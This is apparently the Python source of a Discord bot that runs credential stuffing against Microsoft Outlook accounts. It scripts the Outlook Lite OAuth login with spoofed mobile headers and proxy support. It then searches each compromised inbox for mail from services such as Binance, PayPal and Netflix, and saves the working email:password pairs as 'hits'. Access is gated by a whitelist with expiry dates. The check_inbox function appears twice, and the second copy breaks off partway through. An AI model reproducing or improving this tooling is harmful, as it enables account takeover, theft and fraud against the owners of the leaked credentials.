import asyncio
import functools
import json
import os
import random
import time
import concurrent.futures
import uuid
import shutil
import requests
import aiohttp
from collections import deque, defaultdict
from datetime import datetime, timedelta
from typing import Any, Callable
from threading import Lock

# Terminal colors for better debugging
class Colors:
    GREEN = '\033[92m'  # Valid accounts
    RED = '\033[91m'    # Invalid accounts
    YELLOW = '\033[93m' # Errors/Warnings
    BLUE = '\033[94m'   # Info
    BOLD = '\033[1m'    # Bold text
    RESET = '\033[0m'   # Reset color

import discord
from discord import app_commands
from discord.ext import commands
import re
import base64

WHITELIST_FILE = "whitelist.json"
OWNERS = {1167809343861817445, 765061081588170812}
REQUIRED_GUILD_ID = 1381117538699706438
REQUIRED_ROLE_ID = 1376255933738516480
ALLOWED_CHANNEL_ID = 1376263191050321920
COOLDOWN_SECONDS = 300
BANNER_URL = "https://i.ibb.co/HDDhhVwK/polygon.png"
STALL_TIMEOUT = 30000
HIGH_VALUE_SERVICES = ["Binance", "PayPal", "Netflix"]

ALL_SERVICE_MAPPING = {
    "Oracle": "noreply@verify.signup.us-ashburn-1.oci.oraclecloud.com",
    "Roblox": "no-reply@roblox.com",
    "AMS": "armymenstrike@gmail.com",
    "Facebook": "security@facebookmail.com",
    "Instagram": "security@mail.instagram.com",
    "PUBG": "noreply@pubgmobile.com",
    "Konami": "nintendo-noreply@ccg.nintendo.com",
    "TikTok": "register@account.tiktok.com",
    "Twitter": "info@x.com",
    "PayPal": "service@paypal.com.br",
    "Binance": "do-not-reply@ses.binance.com",
    "Netflix": "info@account.netflix.com",
    "PlayStation": "reply@txn-email.playstation.com",
    "Supercell": "noreply@id.supercell.com",
    "Epicgames": "help@epicgames.com",
    "Spotify": "no-reply@spotify.com",
    "Rockstar": "noreply@rockstargames.com",
    "Xbox": "xboxreps@engage.xbox.com",
    "Microsoft": "account-security-noreply@accountprotection.microsoft.com",
    "Steam": "noreply@steampowered.com",
    "EA Sports": "EA@e.ea.com",
    "Bitkub": "no-reply@bitkub.com",
    "Discord": "noreply@discordapp.com",
    "Minecraft": "noreply@minecraft.net",
    "Gmail": "no-reply@gmail.com",
    "Yahoo": "no-reply@yahoo.com",
    "Outlook": "noreply@outlook.com",
    "AOL": "noreply@aol.com",
    "Hotmail": "noreply@hotmail.com",
    "Zoho": "noreply@zoho.com",
    "ProtonMail": "noreply@protonmail.com",
    "Yandex": "noreply@yandex.ru",
    "GMX": "noreply@gmx.com",
    "Mail.com": "noreply@mail.com",
    "iCloud": "noreply@icloud.com",
    "Amazon": "noreply@amazon.com",
    "eBay": "noreply@ebay.com",
    "Walmart": "noreply@walmart.com",
    "Target": "noreply@target.com",
    "BestBuy": "noreply@bestbuy.com",
    "Costco": "noreply@costco.com",
    "Home Depot": "noreply@homedepot.com",
    "Lowe's": "noreply@lowes.com",
    "IKEA": "noreply@ikea.com",
    "Wayfair": "noreply@wayfair.com",
    "Uber": "noreply@uber.com",
    "Lyft": "noreply@lyft.com",
    "Grab": "noreply@grab.com",
    "Ola": "noreply@ola.com",
    "Airbnb": "noreply@airbnb.com",
    "Booking.com": "noreply@booking.com",
    "Expedia": "noreply@expedia.com",
    "Hotels.com": "noreply@hotels.com",
    "TripAdvisor": "noreply@tripadvisor.com",
    "LinkedIn": "noreply@linkedin.com",
    "Reddit": "noreply@reddit.com",
    "Pinterest": "noreply@pinterest.com",
    "Tumblr": "noreply@tumblr.com",
    "Snapchat": "noreply@snapchat.com",
    "WhatsApp": "noreply@whatsapp.com",
    "WeChat": "noreply@wechat.com",
    "Telegram": "noreply@telegram.com",
    "Zoom": "noreply@zoom.us",
    "Microsoft Teams": "noreply@teams.microsoft.com",
    "Slack": "noreply@slack.com",
    "Skype": "noreply@skype.com",
    "GitHub": "noreply@github.com",
    "GitLab": "noreply@gitlab.com",
    "Bitbucket": "noreply@bitbucket.com",
    "StackOverflow": "noreply@stackoverflow.com",
    "Medium": "noreply@medium.com",
    "WordPress": "noreply@wordpress.com",
    "Blogger": "noreply@blogger.com",
    "Wix": "noreply@wix.com",
    "Squarespace": "noreply@squarespace.com",
    "Weebly": "noreply@weebly.com",
    "Adobe": "noreply@adobe.com",
    "Canva": "noreply@canva.com",
    "Figma": "noreply@figma.com",
    "Sketch": "noreply@sketch.com",
    "Dropbox": "noreply@dropbox.com",
    "Google Drive": "noreply@drive.google.com",
    "OneDrive": "noreply@onedrive.com",
    "Box": "noreply@box.com",
    "Salesforce": "noreply@salesforce.com",
    "HubSpot": "noreply@hubspot.com",
    "Zoho CRM": "noreply@zohocrm.com",
    "SAP": "noreply@sap.com",
    "Oracle": "noreply@oracle.com",
    "Stripe": "noreply@stripe.com",
    "Square": "noreply@square.com",
    "Braintree": "noreply@braintree.com",
    "Visa": "noreply@visa.com",
    "Mastercard": "noreply@mastercard.com",
    "American Express": "noreply@amex.com",
    "Discover": "noreply@discover.com",
    "CNN": "noreply@cnn.com",
    "BBC": "noreply@bbc.com",
    "Fox News": "noreply@foxnews.com",
    "NBC": "noreply@nbc.com",
    "CBS": "noreply@cbs.com",
    "ESPN": "noreply@espn.com",
    "Sky Sports": "noreply@skysports.com",
    "Eurosport": "noreply@eurosport.com",
    "New York Times": "noreply@nytimes.com",
    "Washington Post": "noreply@washingtonpost.com",
    "The Guardian": "noreply@theguardian.com",
    "Hulu": "noreply@hulu.com",
    "Amazon Prime Video": "noreply@primevideo.com",
    "Disney+": "noreply@disneyplus.com",
    "HBO Max": "noreply@hbomax.com",
    "Peacock": "noreply@peacocktv.com",
    "Origin": "noreply@origin.com",
    "Blizzard": "noreply@blizzard.com",
    "Riot Games": "noreply@riotgames.com",
    "SoundCloud": "noreply@soundcloud.com",
    "Pandora": "noreply@pandora.com",
    "Etsy": "noreply@etsy.com",
    "AliExpress": "noreply@aliexpress.com",
    "Alibaba": "noreply@alibaba.com",
    "Trello": "noreply@trello.com",
    "Asana": "noreply@asana.com",
    "Monday.com": "noreply@monday.com",
    "Jira": "noreply@jira.com",
    "Notion": "noreply@notion.com",
    "Evernote": "noreply@evernote.com",
    "Todoist": "noreply@todoist.com",
    "GoDaddy": "noreply@godaddy.com",
    "Namecheap": "noreply@namecheap.com",
    "eToro": "noreply@etoro.com",
    "Robinhood": "noreply@robinhood.com",
    "Coinbase": "noreply@coinbase.com",
    "Kraken": "noreply@kraken.com",
    "Quora": "noreply@quora.com",
    "StackExchange": "noreply@stackexchange.com",
    "Khan Academy": "noreply@khanacademy.org",
    "Coursera": "noreply@coursera.org",
    "Udemy": "noreply@udemy.com",
    "edX": "noreply@edx.org",
    "Zillow": "noreply@zillow.com",
    "Trulia": "noreply@trulia.com",
    "Redfin": "noreply@redfin.com",
    "Mint": "noreply@mint.com",
    "QuickBooks": "noreply@quickbooks.com",
    "TurboTax": "noreply@turbotax.com",
    "Venmo": "noreply@venmo.com",
    "Cash App": "noreply@cashapp.com",
    "Marriott": "noreply@marriott.com",
    "Hilton": "noreply@hilton.com",
    "Hyatt": "noreply@hyatt.com",
    "National Geographic": "noreply@natgeo.com",
    "Nikon": "noreply@nikon.com",
    "Canon": "noreply@canon.com",
    "Sony": "noreply@sony.com",
    "Dell": "noreply@dell.com",
    "HP": "noreply@hp.com",
    "Lenovo": "noreply@lenovo.com",
    "Acer": "noreply@acer.com",
    "Asus": "noreply@asus.com",
    "Intel": "noreply@intel.com",
    "AMD": "noreply@amd.com",
    "IBM": "noreply@ibm.com",
    "Cisco": "noreply@cisco.com",
    "FedEx": "noreply@fedex.com",
    "UPS": "noreply@ups.com",
    "DHL": "noreply@dhl.com",
    "USPS": "noreply@usps.com",
    "Maersk": "noreply@maersk.com",
    "Shell": "noreply@shell.com",
    "BP": "noreply@bp.com",
    "Chevron": "noreply@chevron.com",
    "ExxonMobil": "noreply@exxonmobil.com",
    "Toyota": "noreply@toyota.com",
    "Ford": "noreply@ford.com",
    "General Motors": "noreply@gm.com",
    "Honda": "noreply@honda.com",
    "BMW": "noreply@bmw.com",
    "Mercedes-Benz": "noreply@mercedes-benz.com",
    "Audi": "noreply@audi.com",
    "Volkswagen": "noreply@volkswagen.com",
    "Nissan": "noreply@nissan.com",
    "Panasonic": "noreply@panasonic.com",
    "LG": "noreply@lg.com",
    "Samsung": "noreply@samsung.com",
    "Philips": "noreply@philips.com",
    "Siemens": "noreply@siemens.com",
    "GE": "noreply@ge.com",
    "Caterpillar": "noreply@cat.com",
    "John Deere": "noreply@johndeere.com",
    "3M": "noreply@3m.com",
    "Honeywell": "noreply@honeywell.com",
    "Intuit": "noreply@intuit.com",
    "Wish": "noreply@wish.com",
    "Groupon": "noreply@groupon.com",
    "Fandango": "noreply@fandango.com",
    "IMDb": "noreply@imdb.com",
    "Rotten Tomatoes": "noreply@rottentomatoes.com",
    "GOG": "noreply@gog.com",
    "Itch.io": "noreply@itch.io",
    "Kickstarter": "noreply@kickstarter.com",
    "Indiegogo": "noreply@indiegogo.com"
}

REVERSE_SERVICE_MAPPING = {v: k for k, v in ALL_SERVICE_MAPPING.items()}

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)
user_sessions_lock = Lock()
user_sessions = {}
user_last_used = {}
locked = False

# Message ladder tracking for spam prevention
MESSAGE_LADDER_ROLE_ID = 1376189057956184094
MESSAGE_LADDER_THRESHOLD = 5
MESSAGE_LADDER_DELETE_COUNT = 3
MESSAGE_LADDER_TIMEOUT_MINUTES = 15
# Track last message per channel to detect consecutive messages
channel_last_message = {}  # {channel_id: (user_id, message_id)}
# Track message ladder per user per channel
user_message_ladders = {}  # {(user_id, channel_id): [message_ids]}

# New inbox checker function inserted from def check_inbox

def check_inbox(email, password, keywords, proxy=None):
    try:
        session = requests.Session()
        if proxy:
            session.proxies = {'http': proxy, 'https': proxy}
        headers = {
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
                        "Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,"
                    "image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "return-client-request-id": "false",
            "client-request-id": "205740b4-7709-4500-a45b-b8e12f66c738",
            "x-ms-sso-ignore-sso": "1",
            "correlation-id": str(uuid.uuid4()),
            "x-client-ver": "1.1.0+9e54a0d1",
            "x-client-os": "28",
            "x-client-sku": "MSAL.xplat.android",
            "x-client-src-sku": "MSAL.xplat.android",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
        }
        url = (
            "https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize"
            "?client_info=1&haschrome=1&login_hint=" + str(email) +
            "&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
            "&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
            "&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D"
        )
        response = session.get(url, headers=headers, timeout=10)
        if response.status_code != 200:
            return {"status": "failure", "reason": "Initial request failed"}
        cookies = response.cookies.get_dict()
        server_data = {}
        match = re.search(r"ServerData\s*=\s*({.*?});", response.text, re.DOTALL)
        if match:
            try:
                server_data = json.loads(match.group(1))
            except:
                return {"status": "failure", "reason": "Failed to parse server data"}
        URL = server_data.get("urlPost")
        if not URL:
            return {"status": "failure", "reason": "No urlPost found"}
        PPFT = None
        sft_tag = server_data.get("sFTTag")
        if sft_tag:
            m = re.search(r'name="PPFT".*?value="([^"]+)"', sft_tag)
            if m:
                PPFT = m.group(1)
        if not PPFT:
            return {"status": "failure", "reason": "PPFT token not found"}
        AD = response.url.split("haschrome=1")[0] if "haschrome=1" in response.url else response.url
        MSPRequ = cookies.get("MSPRequ", "")
        uaid = cookies.get("uaid", "")
        RefreshTokenSso = cookies.get("RefreshTokenSso", "")
        MSPOK = cookies.get("MSPOK", "")
        OParams = cookies.get("OParams", "")
        headers = {
            "Host": "login.live.com",
            "Connection": "keep-alive",
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "Origin": "https://login.live.com",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
                        "Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,"
                    "application/signed-exchange;v=b3;q=0.9",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Referer": f"{AD}haschrome=1",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": (
                f"MSPRequ={MSPRequ}; uaid={uaid}; RefreshTokenSso={RefreshTokenSso}; "
                f"MSPOK={MSPOK}; OParams={OParams}; MicrosoftApplicationsTelemetryDeviceId={uuid.uuid4()}"
            )
        }
        login_data = f"i13=1&login={email}&loginfmt={email}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={password}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT={PPFT}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960"
        res = session.post(URL, data=login_data, headers=headers, allow_redirects=False, timeout=10)
        if res.status_code not in [302, 200]:
            return {"status": "failure", "reason": "Invalid credentials"}
        hh = res.headers
        location = hh.get('Location', '')
        if not location or 'code=' not in location:
            return {"status": "failure", "reason": "No auth code received"}
        Code = location.split('code=')[1].split('&')[0]
        cook = res.cookies.get_dict()
        CID = cook.get('MSPCID', '').upper()
        if not CID:
            CID = str(uuid.uuid4()).replace("-", "").upper()[:16]
        urlf = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
        data = {
            "client_info": "1",
            "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
            "grant_type": "authorization_code",
            "code": Code,
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
        }
        responsef = session.post(urlf, data=data, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=10)
        if responsef.status_code != 200:
            return {"status": "failure", "reason": "Token exchange failed"}
        token_data = responsef.json()
        token = token_data.get("access_token")
        client_info_encoded = token_data.get("client_info")
        if not token:
            return {"status": "failure", "reason": "No access token"}
        def decode_client_info(encoded):
            missing_padding = len(encoded) % 4
            if missing_padding != 0:
                encoded += '=' * (4 - missing_padding)
            decoded_bytes = base64.urlsafe_b64decode(encoded)
            return json.loads(decoded_bytes)
        client_info = decode_client_info(client_info_encoded) if client_info_encoded else {}
        puid = client_info.get("uid", "")
        he = {
            "User-Agent": "Outlook-Android/2.0",
            "Pragma": "no-cache",
            "Accept": "application/json",
            "ForceSync": "false",
            "Authorization": f"Bearer {token}",
            "X-AnchorMailbox": f"CID:{CID}",
            "Host": "substrate.office.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }
        r = session.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=he, timeout=10)
        profile_data = r.json()
        if "accounts" in profile_data and profile_data["accounts"]:
            account = profile_data["accounts"][0]
            location = account.get("location", "Unknown")
            if not puid:
                puid = account.get("puid", "")
        else:
            location = "Unknown"
        urlk = f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0"
        headersk = {
            "Host": "outlook.live.com",
            "content-length": "0",
            "x-owa-sessionid": str(uuid.uuid4()),
            "x-req-source": "Mini",
            "authorization": f"Bearer {token}",
            "user-agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36",
            "action": "StartupData",
            "x-owa-correlationid": str(uuid.uuid4()),
            "content-type": "application/json; charset=utf-8",
            "accept": "*/*",
            "origin": "https://outlook.live.com",
            "x-requested-with": "com.microsoft.outlooklite",
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
            "referer": "https://outlook.live.com/",
            "accept-encoding": "gzip, deflate",
            "accept-language": "en-US,en;q=0.9"
        }
        startup_response = session.post(urlk, headers=headersk, data="", timeout=10)
        total_messages_match = re.search(r'"TotalCount":(\d+)', startup_response.text)
        total_messages = total_messages_match.group(1) if total_messages_match else "0"
        captures = {"Location": location, "TotalMessages": total_messages}
        if keywords:
            keyword_list = [k.strip() for k in keywords.split(',')]
            matched_dict = {}
            for k in keyword_list:
                if '@' in k:
                    search_query = f"from:{k}"
                else:
                    search_query = k
                search_headers = {
                    'accept': '*/*',
                    'accept-language': 'en-US',
                    'authorization': f"Bearer {token}",
                    'content-type': 'application/json',
                    'origin': 'https://outlook.live.com',
                    'referer': 'https://outlook.live.com/',
                    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
                    'x-anchormailbox': f'PUID:{puid}@84df9e7f-e9f6-40af-b435-aaaaaaaaaaaa' if puid else f'CID:{CID}',
                }
                search_data = {
                    'Cvid': str(uuid.uuid4()),
                    'Scenario': {'Name': 'owa.react'},
                    'TimeZone': 'Belarus Standard Time',
                    'TextDecorations': 'Off',
                    'EntityRequests': [{
                        'EntityType': 'Message',
                        'ContentSources': ['Exchange'],
                        'Filter': {
                            'Or': [
                                {'Term': {'DistinguishedFolderName': 'msgfolderroot'}},
                                {'Term': {'DistinguishedFolderName': 'DeletedItems'}}
                            ]
                        },
                        'From': 0,
                        'Query': {'QueryString': search_query},
                        'RefiningQueries': None,
                        'Size': 25,
                        'Sort': [
                            {'Field': 'Score', 'SortDirection': 'Desc', 'Count': 7},
                            {'Field': 'Time', 'SortDirection': 'Desc'}
                        ],
                        'EnableTopResults': True,
                        'TopResultsCount': 7
                    }],
                    'QueryAlterationOptions': {
                        'EnableSuggestion': True,
                        'EnableAlteration': True,
                        'SupportedRecourseDisplayTypes': [
                            'Suggestion', 'NoResultModification', 'NoResultFolderRefinerModification',
                            'NoRequeryModification', 'Modification'
                        ]
                    },
                    'LogicalId': str(uuid.uuid4())
                }
                search_response = session.post(
                    'https://outlook.live.com/searchservice/api/v2/query',
                    headers=search_headers,
                    json=search_data,
                    timeout=10
                )
                count = 0
                if search_response.status_code == 200:
                    search_json = search_response.json()
                    if "EntitySets" in search_json and search_json["EntitySets"]:
                        count = search_json["EntitySets"][0]["ResultSets"][0].get("Total", 0)
                matched_dict[k] = count
                if count > 0:
                    keyword_file = f"{k.replace('@', '_').replace('.', '_')}.txt"
                    with open(keyword_file, "a") as f:
                        f.write(f"{email}:{password} | Matched: {count} | Location: {location} | TotalMessages: {total_messages}\n")
            captures["Matched"] = " | ".join([f"{k}:{v}" for k,v in matched_dict.items()])
        return {"status": "success", "email": email, "password": password, "captures": captures}
    except requests.exceptions.Timeout:
        return {"status": "error", "reason": "Timeout"}
    except Exception as e:
        return {"status": "failure", "reason": str(e)[:50]}


def inbox_check_wrapper(user_id: int, email: str, password: str, keywords: str):
    session = get_user_session(user_id)
    if session.get("should_stop"):
        return
    try:
        result = check_inbox(email, password, keywords)
        status = result.get("status")
        if status == "success":
            captures = result.get("captures", {})
            matched = captures.get("Matched", "")
            services_list = []
            if matched:
                for part in matched.split(" | "):
                    if ":" in part:
                        key, val = part.split(":", 1)
                        try:
                            count = int(val)
                        except:
                            count = 0
                        if count > 0:
                            service = REVERSE_SERVICE_MAPPING.get(key.strip())
                            if service:
                                services_list.append(service)
            line = f"{email}:{password}"
            with user_sessions_lock:
                session["good_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
                for service_name in services_list:
                    key = service_name.lower()
                    if line not in session["results_cache"].get(key, set()):
                        session["results_cache"].setdefault(key, set()).add(line)
                        session["service_hits"].setdefault(key, []).append(service_name)
            save_hit_to_hits_file(user_id, email, password, services_list)
        else:
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
    except Exception as e:
        print(f"Error in inbox_check_wrapper for {email}: {e}")
        with user_sessions_lock:
            session["bad_count"] += 1
            session["total_checked"] += 1
            session["total_processed"] = session["total_checked"]



def load_whitelist() -> dict:
    if os.path.exists(WHITELIST_FILE):
        try:
            with open(WHITELIST_FILE, "r") as f:
                return json.load(f)
        except Exception as e:
            print("Error loading whitelist DB:", e)
            return {}
    return {}

def save_whitelist(whitelist: dict) -> None:
    try:
        with open(WHITELIST_FILE, "w") as f:
            json.dump(whitelist, f)
    except Exception as e:
        print("Error saving whitelist DB:", e)

def add_to_whitelist(user_id: int, duration: str) -> None:
    wl = load_whitelist()
    uid_str = str(user_id)
    duration = duration.lower()
    if duration == "lifetime":
        wl[uid_str] = None
    else:
        try:
            if duration.endswith("d"):
                days = int(duration[:-1])
                delta = timedelta(days=days)
            elif duration.endswith("w"):
                weeks = int(duration[:-1])
                delta = timedelta(weeks=weeks)
            elif duration.endswith("m"):
                months = int(duration[:-1])
                delta = timedelta(days=months * 30)
            elif duration.endswith("y"):
                years = int(duration[:-1])
                delta = timedelta(days=years * 365)
            else:
                return
            expiration = (datetime.now() + delta).timestamp()
            wl[uid_str] = expiration
        except ValueError:
            return
    save_whitelist(wl)

def remove_from_whitelist(user_id: int) -> None:
    wl = load_whitelist()
    wl.pop(str(user_id), None)
    save_whitelist(wl)

def is_whitelisted(user_id: int) -> bool:
    wl = load_whitelist()
    uid_str = str(user_id)
    if uid_str not in wl:
        return False
    expiration = wl[uid_str]
    if expiration is None:
        return True
    if datetime.now().timestamp() > expiration:
        remove_from_whitelist(user_id)
        return False
    return True

def get_user_session(user_id: int) -> dict:
    with user_sessions_lock:
        if user_id not in user_sessions:
            user_sessions[user_id] = {
                "should_stop": False,
                "good_count": 0,
                "bad_count": 0,
                "total_checked": 0,
                "service_hits": {},
                "results_cache": {},
                "check_timestamps": deque(maxlen=600),
                "check_type": "inbox",
                "last_progress_time": time.time(),
                "total_lines": 0,
                "total_processed": 0,
                "session_timestamp": datetime.now().strftime("%Y%m%d_%H%M%S"),
                "webhook_url": None,
                "processed_emails": set(),
                "temp_hits": []
            }
        return user_sessions[user_id]

def reset_user_session(user_id: int) -> None:
    with user_sessions_lock:
        processed_file = f"results/temp/{user_id}/processed_{user_id}.txt"
        if os.path.exists(processed_file):
            try:
                os.remove(processed_file)
            except Exception as e:
                print(f"Error removing processed file for user {user_id}: {e}")
        user_sessions[user_id] = {
            "should_stop": False,
            "good_count": 0,
            "bad_count": 0,
            "total_checked": 0,
            "service_hits": {},
            "results_cache": {},
            "check_timestamps": deque(maxlen=600),
            "check_type": "inbox",
            "last_progress_time": time.time(),
            "total_lines": 0,
            "total_processed": 0,
            "session_timestamp": datetime.now().strftime("%Y%m%d_%H%M%S"),
            "webhook_url": None,
            "processed_emails": set(),
            "temp_hits": []
        }

def prepare_user_session_folder(user_id: int):
    temp_path = f"results/temp/{user_id}"
    permanent_path = f"results/permanent/{user_id}"
    try:
        os.makedirs(temp_path, exist_ok=True)
        os.makedirs(permanent_path, exist_ok=True)
        shutil.rmtree(temp_path, ignore_errors=True)
        os.makedirs(temp_path, exist_ok=True)
    except Exception as e:
        print(f"Error preparing session folder for user {user_id}: {e}")

def load_processed_emails(user_id: int) -> set:
    processed_file = f"results/temp/{user_id}/processed_{user_id}.txt"
    processed_emails = set()
    if os.path.exists(processed_file):
        try:
            with open(processed_file, "r", encoding="utf-8") as f:
                processed_emails = set(line.strip() for line in f if line.strip())
        except Exception as e:
            print(f"Error loading processed emails for user {user_id}: {e}")
    return processed_emails


def check_inbox(email: str, password: str, keywords: list[str], proxy: str | None = None) -> dict:
    try:
        session = requests.Session()
        if proxy:
            session.proxies = {'http': proxy, 'https': proxy}
        headers = {
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) "
                "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
                "Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0"
            ),
            "Accept": (
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,"
                "image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9"
            ),
            "return-client-request-id": "false",
            "client-request-id": "205740b4-7709-4500-a45b-b8e12f66c738",
            "x-ms-sso-ignore-sso": "1",
            "correlation-id": str(uuid.uuid4()),
            "x-client-ver": "1.1.0+9e54a0d1",
            "x-client-os": "28",
            "x-client-sku": "MSAL.xplat.android",
            "x-client-src-sku": "MSAL.xplat.android",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
        }
        url = (
            "https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize"
            + "?client_info=1&haschrome=1&login_hint=" + str(email)
            + "&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
            + "&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
            + "&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D"
        )
        response = session.get(url, headers=headers, timeout=10)
        if response.status_code != 200:
            return {"status": "failure", "reason": "Initial request failed"}
        cookies = response.cookies.get_dict()
        server_data = {}
        match = re.search(r"ServerData\s*=\s*({.*?});", response.text, re.DOTALL)
        if match:
            try:
                server_data = json.loads(match.group(1))
            except Exception:
                return {"status": "failure", "reason": "Failed to parse server data"}
        URL = server_data.get("urlPost")
        if not URL:
            return {"status": "failure", "reason": "No urlPost found"}
        PPFT = None
        sft_tag = server_data.get("sFTTag")
        if sft_tag:
            m = re.search(r'name="PPFT".*?value="([^"]+)"', sft_tag)
            if m:
                PPFT = m.group(1)
        if not PPFT:
            return {"status": "failure", "reason": "PPFT token not found"}
        AD = response.url.split("haschrome=1")[0] if "haschrome=1" in response.url else response.url
        MSPRequ = cookies.get("MSPRequ", "")
        uaid = cookies.get("uaid", "")
        RefreshTokenSso = cookies.get("RefreshTokenSso", "")
        MSPOK = cookies.get("MSPOK", "")
        OParams = cookies.get("OParams", "")
        headers2 = {
            "Host": "login.live.com",
            "Connection": "keep-alive",
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "Origin": "https://login.live.com",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": (
                "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) "
                "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 "
                "Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0"
            ),
            "Accept": (
                "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,"
                "application/signed-exchange;v=b3;q=0.9"
            ),
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Referer": f"{AD}haschrome=1",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": (
                f"MSPRequ={MSPRequ}; uaid={uaid}; RefreshTokenSso={RefreshTokenSso}; "
                f"MSPOK={MSPOK}; OParams={OParams}; MicrosoftApplicationsTelemetryDeviceId={uuid.uuid4()}"
            ),
        }
        login_data = (
            f"i13=1&login={email}&loginfmt={email}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit="
            f"&passwd={password}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid="
            f"&PPFT={PPFT}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0"
            f"&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960"
        )
        res = session.post(URL, data=login_data, headers=headers2, allow_redirects=False, timeout=10)
        if res.status_code not in [302, 200]:
            return {"status": "failure", "reason": "Invalid credentials"}
        location = res.headers.get('Location', '')
        if not location or 'code=' not in location:
            return {"status": "failure", "reason": "No auth code received"}
        Code = location.split('code=')[1].split('&')[0]
        cook = res.cookies.get_dict()
        CID = cook.get('MSPCID', '').upper()
        if not CID:
            CID = str(uuid.uuid4()).replace("-", "").upper()[:16]
        urlf = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
        data = {
            "client_info": "1",
            "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
